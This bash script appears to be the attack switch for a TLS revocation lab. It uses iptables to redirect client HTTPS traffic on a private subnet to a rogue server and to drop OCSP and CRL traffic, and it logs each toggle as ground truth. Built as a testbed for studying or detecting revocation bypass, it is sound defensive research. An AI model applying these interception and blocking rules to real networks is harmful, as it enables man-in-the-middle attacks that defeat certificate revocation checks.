#!/bin/bash
# Attack switch: on | on-crl | off | status. Changes are logged to ~/logs/attack_ground_truth.log.
# on: redirect 4433 to rogue, drop OCSP. on-crl: also drop CRL.
set -euo pipefail

CLIENT_IF=$(ip -o -4 addr show | awk '/172\.20\.10\.254\//{print $2}')
HTTPS_IP=172.20.20.10
HTTPS_PORT=4433
ROGUE_PORT=4444
OCSP_IP=172.20.20.20
OCSP_PORT=8888
CRL_IP=172.20.20.30
CRL_PORT=8000
TAG="tls-revocation-lab"
LOG="$HOME/logs/attack_ground_truth.log"
mkdir -p "$(dirname "$LOG")"

log() {
    echo "$(date -u +%Y-%m-%dT%H:%M:%SZ) $*" >> "$LOG"
    echo "$*"
}

add_redirect() {
    iptables -t nat -A PREROUTING -i "$CLIENT_IF" -p tcp -d $HTTPS_IP --dport $HTTPS_PORT \
        -m comment --comment "$TAG" -j DNAT --to-destination "$HTTPS_IP:$ROGUE_PORT"
}

del_redirect() {
    iptables -t nat -D PREROUTING -i "$CLIENT_IF" -p tcp -d $HTTPS_IP --dport $HTTPS_PORT \
        -m comment --comment "$TAG" -j DNAT --to-destination "$HTTPS_IP:$ROGUE_PORT" 2>/dev/null || true
}

add_drop() {
    iptables -A FORWARD -i "$CLIENT_IF" -p tcp -d "$1" --dport "$2" \
        -m comment --comment "$TAG" -j DROP
}

del_drop() {
    iptables -D FORWARD -i "$CLIENT_IF" -p tcp -d "$1" --dport "$2" \
        -m comment --comment "$TAG" -j DROP 2>/dev/null || true
}

remove_all() {
    del_redirect
    del_drop $OCSP_IP $OCSP_PORT
    del_drop $CRL_IP $CRL_PORT
}

case "${1:-status}" in
    on)
        remove_all
        add_redirect
        add_drop $OCSP_IP $OCSP_PORT
        log "ATTACK_ON condition=ocsp-down redirect ${HTTPS_IP}:${HTTPS_PORT}->${ROGUE_PORT} drop_ocsp ${OCSP_IP}:${OCSP_PORT}"
        ;;
    on-crl)
        remove_all
        add_redirect
        add_drop $OCSP_IP $OCSP_PORT
        add_drop $CRL_IP $CRL_PORT
        log "ATTACK_ON condition=crl-blocked redirect ${HTTPS_IP}:${HTTPS_PORT}->${ROGUE_PORT} drop_ocsp ${OCSP_IP}:${OCSP_PORT} drop_crl ${CRL_IP}:${CRL_PORT}"
        ;;
    off)
        remove_all
        log "ATTACK_OFF"
        ;;
    status)
        iptables -t nat -S PREROUTING | grep "$TAG" || echo "no redirect rule"
        iptables -S FORWARD | grep "$TAG" || echo "no OCSP/CRL drop rule"
        ;;
    *)
        echo "usage: $0 on|on-crl|off|status" >&2
        exit 2
        ;;
esac
